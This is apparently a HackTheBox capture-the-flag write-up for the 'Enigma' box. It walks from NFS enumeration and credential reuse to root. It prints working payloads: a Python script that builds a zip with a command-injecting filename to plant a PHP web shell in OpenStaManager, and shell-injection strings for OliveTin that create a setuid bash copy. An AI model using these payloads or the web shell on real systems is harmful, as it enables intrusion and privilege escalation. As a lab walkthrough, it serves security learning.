# Enigma HTB writeup
### Nmap Scan

```bash
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http     nginx 1.24.0 (Ubuntu)
110/tcp  open  pop3     Dovecot pop3d
111/tcp  open  rpcbind  2-4 (RPC #100000)
143/tcp  open  imap     Dovecot imapd (Ubuntu)
993/tcp  open  ssl/imap Dovecot imapd (Ubuntu)
995/tcp  open  ssl/pop3 Dovecot pop3d
2049/tcp open  nfs_acl  3 (RPC #100227)
```

### Shared file

So for this box, rpc was the way. I gathered intel and mounted the shared drive.

```bash
rpcinfo -p $IP
showmount -e $IP
sudo mkdir -p /mnt/enigma
sudo mount -t nfs $IP:/srv/nfs/onboarding /mnt/enigma -o nolock
```

### New subdomain

<img src="https://github.com/Jak0ub/Writeups/blob/main/assets/enigma-htb/0.png">

After listing **/mnt/enigma** i found a pdf which contained credentials for an email account on a new subdomain '*mail001.enigma.htb*'
`kevin:Enigma2024!`

After some enumeration, I realised, that the **Roundcube** service hosted on the new domain wasn't what I had to exploit. I had to step back and try something different. I deduced, that maybe the sender of the only email in the inbox of the only user i was given (sarah), was the way. I tried the same password et voillá. Logged in!

`
sarah:Enigma2024!
`
### Another domain?!
<img src="https://github.com/Jak0ub/Writeups/blob/main/assets/enigma-htb/1.png">

The inbox of sarah contained new domain (support_001.enigma.htb) info and credentials of an admin account for that domain. `admin:Ne3s4rtars78s`
### CVE 2025-69212
The domain was hosting **openstamanager 2.9.8**. I found an exploit and got a shell. Here's how:

```bash
cd /tmp
python3
import zipfile

cmd = "cd files && echo '<?php system($_GET[\"c\"]); ?>' > SHELL.php"
malicious_filename = f'invoice.p7m";{cmd};echo ".p7m'

with zipfile.ZipFile('exploit.zip', 'w') as zf:
    zf.writestr(malicious_filename, b"DUMMY_P7M_CONTENT")
exit()
```

After creating the payload, I went to the site `sales>sales invoices>importazione FE`. I posted the zip file and then ran the following on my pc

```bash
curl "http://support_001.enigma.htb/files/SHELL.php?c=id"
$> uid=33(www-data) gid=33(www-data) groups=33(www-data)
```
Then I created revshell payload, used url encoding and sent it

### Shell

After acquiring a shell, I scaned the entire box and found **OliveTin service on port 1337**. For now, the service was not available, but this discovery will matter later. I wasted some time here, but again, after a few minutes I went back to the previous step.

### Another CVE? 2025-69215

I found another CVE for the OpenStaManager service, which allows me to extract a database informations from local db which I found active on port 3306. I even tested it, but there was no luck, so I tried this exploit. 

```bash
======================================================================
 EXTRACTION SUMMARY
======================================================================

  Database Version........................ 8.0.46-0ubuntu0.24.04.3
  Database Name........................... openstamanager
  Current User............................ brollin@localhost
  Admin Username.......................... admin
  Admin Email............................. admin@enigma.htb
  Admin Password Hash (1-30).............. $2y$10$rTJVUNyGGKPlhw2cFdf5AeD
  Admin Password Hash (31-60)............. HVMhnIChddcHx2XxVLMQS2KsuSz4Pu
  Total Users............................. 2
  First Table............................. an_anagrafiche

  ==================================================================
  Full Admin Password Hash: $2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu
  ==================================================================

```

I tried to crack the hash, but no luck there. I then noticed the "Total Users" row in the output, there were 2 users in *zz_users table*. I then edited the script for my own use, and extracted the following db dump:

```bash
  ==================================================================
  HASHES EXPORT (hashcat -m 3200)
  ==================================================================

  admin                $2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu
  haris                $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC
```

### Hash cracking

```bash
hashcat -m 3200 '$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC' ~/tools/rockyou.txt 
```
After literally a few secods I've got the password. `bestfriends`

```bash
$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC:bestfriends
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 3200 (bcrypt $2*$, Blowfish (Unix))
Hash.Target......: $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNp...ZDr6eC
```

### Proper shell

Now i switched users (`su haris`) and entered the password.
For a better workflow, I created ssh keys pair to use ssh and no longer rely on `/usr/bin/script -qc /bin/bash /dev/null && export TERM=xterm`. Why? The ssh on this box didn't allow password connection, only private ssh-key connection.


### New service? CVE-2026-27626 

<img src="https://github.com/Jak0ub/Writeups/blob/main/assets/enigma-htb/2.png">

Now I'm finally able to access the OliveTin service. I used chisel to foward it to my local machine and found as much as I could about the service. I then read all config files on the victim machine and came to CVE-2026-27626 exploit.

After reading about this exploit, I eventually came to "backup_database" action in dashboard menu. The only argument that mattered on that site was the password arg.

I entered:

```bash
'; touch /tmp/hello; echo '
``` 

The RCE was confirmed by the ssh session! I then edited the payload into this:

```bash
'; cp /bin/bash /tmp/enigma_root && chmod +s /tmp/enigma_root; echo '
```

Then I used the ssh shell to execute this:

```bash
/tmp/enigma_root -p
```

And now I'm root!

